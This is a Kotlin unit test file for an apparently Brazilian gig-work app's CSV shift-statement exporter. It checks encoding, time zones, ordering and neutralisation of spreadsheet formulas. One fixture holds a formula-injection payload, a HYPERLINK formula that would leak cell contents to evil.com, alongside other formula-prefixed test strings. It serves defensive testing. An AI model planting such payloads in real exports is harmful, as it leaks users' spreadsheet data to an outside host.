package br.com.frila.feature.perfil

import br.com.frila.core.rede.CancelamentoDoTurnoDto
import br.com.frila.core.rede.PerfilPublicoDto
import br.com.frila.core.rede.ReputacaoDto
import br.com.frila.core.rede.TurnoDto
import br.com.frila.core.rede.VagaResumoDto
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertTrue
import org.junit.Rule
import org.junit.Test
import org.junit.rules.TemporaryFolder

/**
 * Extrato CSV gerado no aparelho: alinhado à Edge Function `/exportar-turnos` (backend #890)
 * em cabeçalhos, BOM UTF-8, `\r\n`, formato `dd/MM/yyyy`, ausência `-`, proteção contra fórmulas
 * (`neutralizarFormulaCsv` / `escaparCelulaCsv`), ordem e fuso de Brasília.
 */
class GeradorExtratoCsvTest {

    @get:Rule
    val pasta = TemporaryFolder()

    private val cabecalho =
        "Data,Função,Início Previsto,Fim Previsto,Checkin,Checkout,Valor Acordado,Contraparte,Status"
    private val valor = "\"R$ 160,00\""

    private fun turno(
        id: String = "t1",
        funcao: String = "garçom",
        contraparte: String = "Bar do Zé",
        verificacao: String = "pendente",
        estado: String = "cumprida",
        inicioEm: String = "2026-11-01T21:00:00Z",
        fimEm: String = "2026-11-02T03:00:00Z",
        checkinEm: String? = null,
        checkoutEm: String? = null,
        valorCentavos: Long = 16_000L,
        cancelamento: CancelamentoDoTurnoDto? = null,
    ) = TurnoDto(
        id = id,
        posicaoId = "posicao-$id",
        vaga = VagaResumoDto(
            id = "vaga-$id",
            funcao = funcao,
            local = "SQN 108",
            regiaoAdministrativa = "Asa Norte",
            inicioEm = inicioEm,
            fimEm = fimEm,
            valorCentavos = valorCentavos,
        ),
        contraparte = PerfilPublicoDto(
            id = "e1",
            tipo = "estabelecimento",
            nome = contraparte,
            reputacao = ReputacaoDto(positivas = 1, total = 1, turnosConsiderados = 1, turnosRealizados = 1),
        ),
        checkinEm = checkinEm,
        checkoutEm = checkoutEm,
        verificacao = verificacao,
        valorAcordadoCentavos = valorCentavos,
        podeAvaliar = false,
        estado = estado,
        cancelamento = cancelamento,
    )

    private fun gerar(vararg turnos: TurnoDto): String =
        GeradorExtratoCsv.gerar(pasta.root, turnos.toList(), "extrato.csv").readText(Charsets.UTF_8)

    /** A única linha de dados, conferindo BOM UTF-8, cabeçalho de 9 colunas e separador CRLF. */
    private fun linhaUnica(turno: TurnoDto): String {
        val texto = gerar(turno)
        val prefixo = "${GeradorExtratoCsv.BOM_UTF8}$cabecalho\r\n"
        assertTrue("CSV deve iniciar com BOM UTF-8 e cabeçalho CRLF: $texto", texto.startsWith(prefixo))
        assertFalse("CSV não deve terminar com quebra extra", texto.endsWith("\r\n"))
        return texto.removePrefix(prefixo)
    }

    @Test
    fun `saida do Android bate linha por linha com a do servidor no backend 890`() {
        val fixture = requireNotNull(javaClass.getResourceAsStream("/exportar-turnos-servidor-890.csv"))
            .bufferedReader(Charsets.UTF_8)
            .readText()

        val turnosDoServidor = listOf(
            turno(
                id = "t1",
                funcao = "limpeza pós-evento",
                contraparte = "João Vitor Sá",
                verificacao = "verificado",
                estado = "cumprida",
                inicioEm = "2026-09-22T18:00:00Z",
                fimEm = "2026-09-23T02:00:00Z",
                checkinEm = "2026-09-22T18:02:00Z",
                checkoutEm = "2026-09-23T02:05:00Z",
                valorCentavos = 14_000L,
            ),
            turno(
                id = "t2",
                funcao = "limpeza pós-evento",
                contraparte = "Carla Nunes",
                verificacao = "nao_verificado",
                estado = "cumprida",
                inicioEm = "2026-09-22T18:00:00Z",
                fimEm = "2026-09-23T02:00:00Z",
                checkinEm = "2026-09-22T18:25:00Z",
                checkoutEm = "2026-09-23T02:00:00Z",
                valorCentavos = 14_000L,
            ),
            turno(
                id = "t3",
                funcao = "limpeza pós-evento",
                contraparte = "João Vitor Sá",
                verificacao = "nao_verificado",
                estado = "cancelada",
                inicioEm = "2026-09-22T18:00:00Z",
                fimEm = "2026-09-23T02:00:00Z",
                valorCentavos = 14_000L,
            ),
            turno(
                id = "t4",
                funcao = "limpeza pós-evento",
                contraparte = "João Vitor Sá",
                verificacao = "pendente",
                estado = "cancelada",
                inicioEm = "2026-09-22T18:00:00Z",
                fimEm = "2026-09-23T02:00:00Z",
                valorCentavos = 14_000L,
            ),
            turno(
                id = "t5",
                funcao = "limpeza pós-evento",
                contraparte = "João Vitor Sá",
                verificacao = "pendente",
                estado = "confirmada",
                inicioEm = "2026-09-22T18:00:00Z",
                fimEm = "2026-09-23T02:00:00Z",
                valorCentavos = 14_000L,
            ),
            turno(
                id = "t6",
                funcao = "=HYPERLINK(\"http://evil.com?leak=\"&A1; \"Clique aqui\")",
                contraparte = "Maria-José Bar e Restaurante",
                verificacao = "verificado",
                estado = "cumprida",
                inicioEm = "2026-09-21T18:00:00Z",
                fimEm = "2026-09-22T02:00:00Z",
                valorCentavos = 15_000L,
            ),
        )

        val gerado = gerar(*turnosDoServidor.toTypedArray())

        assertEquals(fixture.split("\r\n"), gerado.split("\r\n"))
        assertEquals(fixture, gerado)
    }

    @Test
    fun `tab seguido de formula ganha o apostrofo e nao vai entre aspas`() {
        assertEquals(
            "01/11/2026,'\t=1,18:00,00:00,-,-,$valor,Bar do Zé,Pendente",
            linhaUnica(turno(funcao = "\t=1")),
        )
    }

    @Test
    fun `nome com retorno de carro vai entre aspas`() {
        assertEquals(
            "01/11/2026,garçom,18:00,00:00,-,-,$valor,\"Bar\rdo Zé\",Pendente",
            linhaUnica(turno(contraparte = "Bar\rdo Zé")),
        )
    }

    @Test
    fun `retorno de carro no inicio ganha o apostrofo e as aspas`() {
        assertEquals(
            "01/11/2026,garçom,18:00,00:00,-,-,$valor,\"'\r=1\",Pendente",
            linhaUnica(turno(contraparte = "\r=1")),
        )
    }

    @Test
    fun `virgula e aspas citam o campo e dobram as aspas internas`() {
        assertEquals(
            "01/11/2026,garçom,18:00,00:00,-,-,$valor,\"Bar \"\"do\"\" Zé, Asa Norte\",Pendente",
            linhaUnica(turno(contraparte = "Bar \"do\" Zé, Asa Norte")),
        )
    }

    @Test
    fun `cada caractere de formula do backend ganha o apostrofo`() {
        for (formula in listOf("=SOMA(A1)", "+5561", "-1", "@x", "\tx", "\rx")) {
            assertEquals(formula, "'$formula", GeradorExtratoCsv.escaparCsv(formula).removeSurrounding("\""))
        }
    }

    @Test
    fun `os marcadores de ausencia - e -- ficam como estao, como no backend`() {
        assertEquals("-", GeradorExtratoCsv.escaparCsv("-"))
        assertEquals("--", GeradorExtratoCsv.escaparCsv("--"))
        assertEquals("", GeradorExtratoCsv.escaparCsv(""))
        assertEquals("garçom", GeradorExtratoCsv.escaparCsv("garçom"))
    }

    @Test
    fun `turnos saem do mais antigo para o mais recente com desempate por id crescente`() {
        val texto = gerar(
            turno(id = "c", funcao = "recente", inicioEm = "2026-11-20T21:00:00Z"),
            turno(id = "b2", funcao = "meio-b", inicioEm = "2026-11-01T21:00:00Z"),
            turno(id = "a", funcao = "antigo", inicioEm = "2026-10-01T21:00:00Z"),
            turno(id = "b1", funcao = "meio-a", inicioEm = "2026-11-01T21:00:00Z"),
        )

        val funcoes = texto.removePrefix(GeradorExtratoCsv.BOM_UTF8).split("\r\n").drop(1).map { it.split(",")[1] }
        assertEquals(listOf("antigo", "meio-a", "meio-b", "recente"), funcoes)
    }

    @Test
    fun `fuso de Sao Paulo - 02h30Z sai como o dia anterior, as 23h30`() {
        val linha = linhaUnica(
            turno(
                inicioEm = "2026-11-02T02:30:00Z",
                fimEm = "2026-11-02T09:00:00Z",
                checkinEm = "2026-11-02T02:30:00Z",
                checkoutEm = "2026-11-02T08:15:00Z",
                verificacao = "nao_verificado",
            ),
        )

        assertEquals("01/11/2026,garçom,23:30,06:00,23:30,05:15,$valor,Bar do Zé,Não verificado", linha)
    }

    @Test
    fun `turno cancelado sai como Cancelado mesmo com verificacao nao_verificado`() {
        val linha = linhaUnica(turno(verificacao = "nao_verificado", estado = "cancelada"))

        assertEquals("01/11/2026,garçom,18:00,00:00,-,-,$valor,Bar do Zé,Cancelado", linha)
    }

    @Test
    fun `turno confirmado com objeto cancelamento preenchido nao sai como Cancelado no CSV`() {
        val linha = linhaUnica(
            turno(
                verificacao = "pendente",
                estado = "confirmada",
                cancelamento = CancelamentoDoTurnoDto(
                    causa = "outro",
                    falta = false,
                    canceladaEm = "2026-11-01T18:00:00Z",
                ),
            ),
        )

        assertEquals("01/11/2026,garçom,18:00,00:00,-,-,$valor,Bar do Zé,Pendente", linha)
    }
}
